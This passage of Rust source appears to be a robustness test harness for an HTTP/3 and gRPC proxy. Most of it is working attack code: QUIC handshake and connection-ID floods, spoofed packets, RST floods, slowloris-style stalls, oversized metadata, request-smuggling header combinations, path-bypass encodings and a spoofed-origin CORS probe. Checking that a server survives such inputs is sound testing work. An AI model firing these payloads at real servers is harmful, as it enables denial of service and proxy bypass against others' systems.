                    "send_stopped err={} sent={} closed={}",
                    e,
                    total_sent,
                    session.conn.is_closed()
                ));
            }
        }
        if total_sent % (64 * 1024) < 16 * 1024 {
            pump_io(&mut session);
            let _ = drain_events(&mut session);
        }
        if session.conn.is_closed() {
            break;
        }
    }
    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "sent={} status={:?} closed={}",
        total_sent,
        last_status,
        session.conn.is_closed()
    ))
}

/// F-103 S-G-H3-10: Content-Length 極大 + ボディ未送でストリーム保持（Infinite Streaming 近似）。
fn grpc_infinite_streaming(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let mut headers = grpc_base_headers(host, path);
    // 極大 Content-Length を宣言しボディはほとんど送らない
    headers.push(quiche::h3::Header::new(
        b"content-length",
        b"999999999",
    ));
    let stream_id = session
        .h3
        .send_request(&mut session.conn, &headers, false)?;
    // LPM ヘッダのみ（巨大 length 宣言）
    let partial = [0u8, 0x3b, 0x9a, 0xca, 0x00]; // length = ~1e9
    let _ = session
        .h3
        .send_body(&mut session.conn, stream_id, &partial, false);
    pump_io(&mut session);
    let _ = drain_events(&mut session);

    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            return Ok(format!(
                "conn_closed early stream_id={} held_ms={}",
                stream_id,
                start.elapsed().as_millis()
            ));
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    // 強制終了
    let _ = session
        .conn
        .stream_shutdown(stream_id, quiche::Shutdown::Write, 0);
    pump_io(&mut session);
    Ok(format!(
        "held_ms={} stream_id={} closed={}",
        start.elapsed().as_millis(),
        stream_id,
        session.conn.is_closed()
    ))
}

/// F-103 S-G-H3-11: LPM を 1 バイトずつ遅延送信（Fragmented LPM over QUIC STREAM）。
fn grpc_fragmented_lpm(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    // slowloris と同等だが LPM 構造を明示（flags+len+payload 全体を 1B 刻み）
    grpc_slowloris(host, port, path).map(|s| format!("fragmented:{}", s))
}

/// F-103 S-G-H3-12: URL エンコード / パストラバーサル風で gRPC パスすり抜けを試行。
fn grpc_path_bypass(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let paths = [
        "/grpc.test.v1.TestService%2FUnaryCall",
        "/grpc.test.v1.TestService/..%2fUnaryCall",
        "/./grpc.test.v1.TestService/UnaryCall",
        "/%67rpc.test.v1.TestService/UnaryCall",
    ];
    let mut results = Vec::new();
    for p in &paths {
        let mut session = match establish_h3(host, port, 15_000) {
            Ok(s) => s,
            Err(e) => {
                results.push(format!("{}:connect_err={}", p, e));
                continue;
            }
        };
        let headers = grpc_base_headers(host, p);
        let body = [0u8, 0, 0, 0, 0];
        let sid = match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(id) => id,
            Err(e) => {
                results.push(format!("{}:send_err={}", p, e));
                continue;
            }
        };
        let _ = session.h3.send_body(&mut session.conn, sid, &body, true);
        pump_io(&mut session);
        let start = Instant::now();
        let mut last_status = None;
        while start.elapsed() < Duration::from_secs(5) {
            pump_io(&mut session);
            let (st, fin) = drain_events(&mut session);
            if st.is_some() {
                last_status = st;
            }
            if fin || session.conn.is_closed() {
                break;
            }
        }
        results.push(format!("{}:status={:?}", p, last_status));
    }
    Ok(results.join("; "))
}

/// F-103 S-G-H3-13: 巨大メタデータ + 異常 LPM で WASM 経路を刺激し crash しないこと。
fn grpc_wasm_crash(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 20_000)?;
    let mut headers = grpc_base_headers(host, path);
    let bomb = "X".repeat(8000);
    headers.push(quiche::h3::Header::new(b"x-wasm-crash", bomb.as_bytes()));
    // 不正 LPM: flags=0 + length=0xffffffff
    let body = [0u8, 0xff, 0xff, 0xff, 0xff];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "status={:?} closed={}",
        last_status,
        session.conn.is_closed()
    ))
}

/// F-103 S-H3-18: コントロール/QPACK ストリーム相当の乱用（不正フレーム・早期切断刺激）。
fn control_stream_abuse(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    // 正常 GET で H3 を確立
    let headers = vec![
        quiche::h3::Header::new(b":method", b"GET"),
        quiche::h3::Header::new(b":path", b"/"),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
    ];
    let _ = session.h3.send_request(&mut session.conn, &headers, true);
    pump_io(&mut session);
    let _ = drain_events(&mut session);

    // uni 制御ストリーム ID 風に raw シャットダウンを連打（0, 2, 3 は H3 制御系）
    for sid in [0u64, 2, 3, 6, 7, 10, 11] {
        let _ = session
            .conn
            .stream_shutdown(sid, quiche::Shutdown::Write, 0x010c); // H3_CLOSED_CRITICAL_STREAM 相当
        let _ = session
            .conn
            .stream_shutdown(sid, quiche::Shutdown::Read, 0x010c);
    }
    // ゴミ UDP を重ねてプロトコル違反を刺激
    for _ in 0..30 {
        let mut junk = [0u8; 64];
        junk[0] = 0x40;
        getrandom::getrandom(&mut junk[1..]).ok();
        let _ = session.socket.send(&junk);
    }
    pump_io(&mut session);
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(3) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    Ok(format!("closed={}", session.conn.is_closed()))
}

/// F-103 S-H3-19: 多数の偽 CID / Initial で CID 管理メモリ枯渇を近似。
fn cid_exhaustion(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    // handshake_flood を大規模化（DCID 毎回変更）
    let sent = handshake_flood(host, port, 2000)?;
    // short-header 風も大量送信
    let spoofed = cid_spoof(host, port)?;
    Ok(format!("initial_flood={} short_spoof={}", sent, spoofed))
}

/// F-103 S-H3-20: 不正 Retry / Token 風 Initial を送り安全に破棄されること。
fn token_spoofing(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(200)))?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    let mut sent = 0usize;
    let mut recv = 0usize;
    // Retry 風 long header (type bits) + 無効 token 付き Initial 風
    for i in 0..100 {
        let mut pkt = vec![0u8; 1200];
        // Long header: Retry type pattern 0xf0 系 / Initial 0xc0
        pkt[0] = if i % 2 == 0 { 0xf0 } else { 0xc0 };
        pkt[1..5].copy_from_slice(&1u32.to_be_bytes());
        pkt[5] = 8; // DCID len
        getrandom::getrandom(&mut pkt[6..14]).ok();
        pkt[14] = 8; // SCID len
        getrandom::getrandom(&mut pkt[15..23]).ok();
        // Token length 風 + 乱数 token
        pkt[23] = 32;
        getrandom::getrandom(&mut pkt[24..56]).ok();
        getrandom::getrandom(&mut pkt[56..]).ok();
        if socket.send(&pkt).is_ok() {
            sent += 1;
        }
        let mut buf = [0u8; 2048];
        if let Ok(n) = socket.recv(&mut buf) {
            recv += n;
        }
    }
    Ok(format!("sent={} recv_bytes={}", sent, recv))
}

fn send_http3_get(host: &str, port: u16, path: &str) -> Result<usize, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"GET"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
    ];

    let stream_id = session.h3.send_request(&mut session.conn, &headers, true)?;
    pump_io(&mut session);

    let mut response_size = 0usize;
    let mut status: Option<u16> = None;
    let start = Instant::now();
    let timeout = Duration::from_secs(15);

    while start.elapsed() < timeout {
        match session.socket.recv(&mut session.buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: session.peer_addr,
                    to: session.socket.local_addr()?,
                };
                session.conn.recv(&mut session.buf[..len], recv_info)?;
            }
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut =>
            {
                if session.conn.is_closed() {
                    break;
                }
            }
            Err(e) => return Err(Box::new(e)),
        }

        loop {
            match session.h3.poll(&mut session.conn) {
                Ok((id, quiche::h3::Event::Headers { list, .. })) if id == stream_id => {
                    for h in &list {
                        if h.name() == b":status" {
                            status = std::str::from_utf8(h.value())
                                .ok()
                                .and_then(|s| s.parse().ok());
                        }
                        response_size += h.name().len() + h.value().len();
                    }
                }
                Ok((id, quiche::h3::Event::Data)) if id == stream_id => {
                    while let Ok(read) =
                        session.h3.recv_body(&mut session.conn, id, &mut session.buf)
                    {
                        response_size += read;
                    }
                    if matches!(status, Some(200) | Some(301) | Some(302)) && response_size > 0 {
                        return Ok(response_size);
                    }
                }
                Ok((id, quiche::h3::Event::Finished)) if id == stream_id => match status {
                    Some(200) | Some(301) | Some(302) => return Ok(response_size),
                    Some(code) => return Err(format!("unexpected status {}", code).into()),
                    None => return Err("no :status header".into()),
                },
                Ok(_) => {}
                Err(quiche::h3::Error::Done) => break,
                Err(e) => return Err(Box::new(e)),
            }
        }

        while let Ok((write, _)) = session.conn.send(&mut session.out) {
            session.socket.send(&session.out[..write])?;
        }
        if session.conn.is_closed() {
            break;
        }
    }

    Err("HTTP/3 response timeout".into())
}

/// F-107 S-G-H3-14: 巨大 grpc-timeout メタデータを HTTP/3 で送りクラッシュしないこと。
fn grpc_oversized_metadata(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    // 4000 桁の "9" を grpc-timeout に付与（H2 h2c_oversized_metadata 相当）
    let big_timeout = "9".repeat(4000);
    let mut headers = grpc_base_headers(host, path);
    headers.push(quiche::h3::Header::new(
        b"grpc-timeout",
        big_timeout.as_bytes(),
    ));
    // 最小 LPM: flags=0 length=2 body={}
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "status={:?} closed={} timeout_len={}",
        last_status,
        session.conn.is_closed(),
        big_timeout.len()
    ))
}

/// F-107 S-G-H3-15: 短命 gRPC over H3 ストリームを大量生成・即リセットする RST フラッド。
fn grpc_rst_flood(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = grpc_base_headers(host, path);
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let mut opened = 0u32;
    let mut reset = 0u32;
    let mut errors = 0u32;

    for _ in 0..40 {
        match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(stream_id) => {
                opened += 1;
                let _ = session
                    .h3
                    .send_body(&mut session.conn, stream_id, &body, false);
                // 即 RESET（STOP_SENDING / RESET_STREAM 相当）
                let _ = session
                    .conn
                    .stream_shutdown(stream_id, quiche::Shutdown::Write, 0);
                let _ = session
                    .conn
                    .stream_shutdown(stream_id, quiche::Shutdown::Read, 0);
                reset += 1;
            }
            Err(_) => {
                errors += 1;
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }

    // 生存確認用に少し drain
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(2) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }

    Ok(format!(
        "opened={} reset={} errors={} closed={}",
        opened,
        reset,
        errors,
        session.conn.is_closed()
    ))
}

/// F-107 S-G-H3-16: gRPC-Web-Text 不正 Base64 ボディを HTTP/3 で送る。
fn grpc_web_text_invalid_b64(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web-text"),
        quiche::h3::Header::new(b"accept", b"application/grpc-web-text"),
    ];
    let body = b"!!!not-base64!!!";
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("status={:?}", last_status))
}

/// F-107 S-G-H3-17: gRPC-Web over HTTP/3 で巨大メタデータ（grpc-timeout）を送る。
fn grpc_web_oversized_metadata(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let big_timeout = "9".repeat(4000);
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web+proto"),
        quiche::h3::Header::new(b"te", b"trailers"),
        quiche::h3::Header::new(b"grpc-timeout", big_timeout.as_bytes()),
    ];
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "status={:?} closed={} timeout_len={}",
        last_status,
        session.conn.is_closed(),
        big_timeout.len()
    ))
}

/// 共通: リクエスト送信後に status / closed を待つ。
fn wait_status(
    session: &mut H3Session,
    timeout: Duration,
) -> Result<(Option<u16>, bool), Box<dyn std::error::Error>> {
    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < timeout {
        pump_io(session);
        let (st, fin) = drain_events(session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok((last_status, session.conn.is_closed()))
}

/// F-109 S-H3-SMUG: Content-Length と Transfer-Encoding を同時付与（H3→H1 変換時スマグリング刺激）。
/// HTTP/3 自体に TE は無いが、不正ヘッダを注入してプロキシが拒否/無害化することを検証する。
fn smuggling_cl_te(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/octet-stream"),
        quiche::h3::Header::new(b"content-length", b"6"),
        quiche::h3::Header::new(b"transfer-encoding", b"chunked"),
    ];
    let body = b"0\r\n\r\nX";
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109: 重複 Content-Length ヘッダ注入。
fn smuggling_dup_cl(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"text/plain"),
        quiche::h3::Header::new(b"content-length", b"5"),
        quiche::h3::Header::new(b"content-length", b"6"),
    ];
    let body = b"hello!";
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109: Transfer-Encoding: chunked 単独注入（H3 上の TE ヘッダ）。
fn smuggling_te_inject(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"text/plain"),
        quiche::h3::Header::new(b"transfer-encoding", b"chunked"),
    ];
    let body = b"5\r\nhello\r\n0\r\n\r\n";
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109 S-H3-WS: Extended CONNECT 風だが :protocol 欠落 / 不正キー。
fn websocket_bad_connect(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let ws_path = if path == "/" { "/ws/" } else { path };
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"CONNECT"),
        quiche::h3::Header::new(b":path", ws_path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"sec-websocket-version", b"13"),
        quiche::h3::Header::new(b"sec-websocket-key", b"not-valid-base64!!!"),
    ];
    let _stream_id = session.h3.send_request(&mut session.conn, &headers, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109: CONNECT に :protocol 欠落のみ（RFC 9220 違反）。
fn websocket_missing_protocol(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let ws_path = if path == "/" { "/ws/" } else { path };
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"CONNECT"),
        quiche::h3::Header::new(b":path", ws_path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"sec-websocket-version", b"13"),
        quiche::h3::Header::new(b"sec-websocket-key", b"dGhlIHNhbXBsZSBub25jZQ=="),
    ];
    let _stream_id = session.h3.send_request(&mut session.conn, &headers, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109 S-G-WEB-H3: gRPC-Web でクライアントが grpc-status をスプーフィング。
fn grpc_web_status_spoof(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web"),
        quiche::h3::Header::new(b"accept", b"application/grpc-web"),
        quiche::h3::Header::new(b"grpc-status", b"0"),
        quiche::h3::Header::new(b"grpc-message", b"spoofed"),
    ];
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}

/// F-109: 不正 Origin 付き gRPC-Web（CORS バイパス刺激）。
fn grpc_web_cors_origin(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web"),
        quiche::h3::Header::new(b"accept", b"application/grpc-web"),
        quiche::h3::Header::new(b"origin", b"https://evil.attacker.example"),
    ];
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);
    let (st, closed) = wait_status(&mut session, Duration::from_secs(8))?;
    Ok(format!("status={:?} closed={}", st, closed))
}
